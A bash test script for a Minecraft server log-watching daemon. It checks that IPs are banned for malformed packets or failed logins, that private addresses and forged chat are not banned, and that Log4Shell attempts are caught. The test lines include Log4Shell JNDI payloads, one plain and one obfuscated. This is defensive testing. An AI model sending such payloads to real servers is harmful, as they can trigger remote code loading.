#!/bin/bash
fail() { echo "FAIL : $1"; exit 1; }
cd "$(dirname "$0")/../src/lib" || exit 1
source guard_daemon.sh
bans=""
nft() { [ "$1 $2" = "add element" ] && bans+="${6#\{ } "; return 0; }
pre="[12:00:00] [Server thread/INFO]"
line() { guard_line srv "$1" >/dev/null; }
expect() { [[ "$bans" == "$1"* ]] && { [ -n "$1" ] || [ -z "$bans" ]; } || fail "$2: got '$bans'"; bans="" strikes=(); }
repeat() { local i; for i in {1..5}; do line "$1"; done; }

bad="lost connection: Internal Exception: io.netty.handler.codec.DecoderException: Badly compressed packet"
for i in 1 2 3 4; do line "$pre: /8.8.8.8:50$i $bad"; done
expect "" "4 bad packets"
repeat "$pre: /8.8.8.8:501 $bad"
expect "8.8.8.8 timeout 1h" "5 bad packets"
repeat "$pre: Bob (/8.8.8.8:501) lost connection: Failed to verify username!"
expect "8.8.8.8 timeout 1h" "bad logins"
repeat "$pre: Disconnecting com.mojang.authlib.GameProfile@1a[id=<null>,name=Bob,properties={},legacy=false] (/8.8.8.8:501): Failed to verify username!"
expect "8.8.8.8 timeout 1h" "old log format"
repeat "[12:00:00] [Server thread/INFO] [minecraft/Server]: /127.44.5.6:501 $bad"
expect "127.44.5.6 timeout 1h" "a playit player"
repeat "$pre: /[2001:db8::7]:501 $bad"
expect "2001:db8::7 timeout 1h" "IPv6"
repeat "[12:00:00 INFO]: Bob (/8.8.8.8:501) lost connection: Failed to verify username!"
expect "8.8.8.8 timeout 1h" "the log format of Paper"
for ip in 127.0.0.1 10.1.1.1 192.168.1.5 172.20.0.1 100.101.1.1 "[fd7a:115c::1]" "[::1]"; do repeat "$pre: /$ip:501 $bad"; done
expect "" "private addresses"
repeat "$pre: Bob (/8.8.8.8:501) lost connection: Disconnected"
expect "" "normal disconnects"

for chat in "<Eve> /9.9.9.9:1 $bad" "[Not Secure] <Eve> ]: /9.9.9.9:1 $bad" "<Eve> Bob (/9.9.9.9:1) $bad" \
    "* Eve (/9.9.9.9:1) $bad" "[Eve] (/9.9.9.9:1) $bad" "[Eve] /9.9.9.9:1 $bad" "Eve: (/9.9.9.9:1) $bad" "Eve: /9.9.9.9:1 $bad" \
    "<Eve> Bob[/9.9.9.9:1] logged in with entity id 5"; do
    repeat "$pre: $chat"
done
expect "" "forged chat"

line "$pre: Eve[/7.7.7.7:99] logged in with entity id 12 at (1, 2, 3)"
line "$pre: <Eve> hello \${name}"
expect "" "harmless chat"
line "$pre: <Eve> \${jndi:ldap://x/a}"
expect "7.7.7.7 timeout 24h" "Log4Shell"
line "$pre: [Not Secure] <Eve> \${\${lower:j}ndi:ldap://x/a}"
expect "7.7.7.7 timeout 24h" "hidden Log4Shell"
echo "OK"
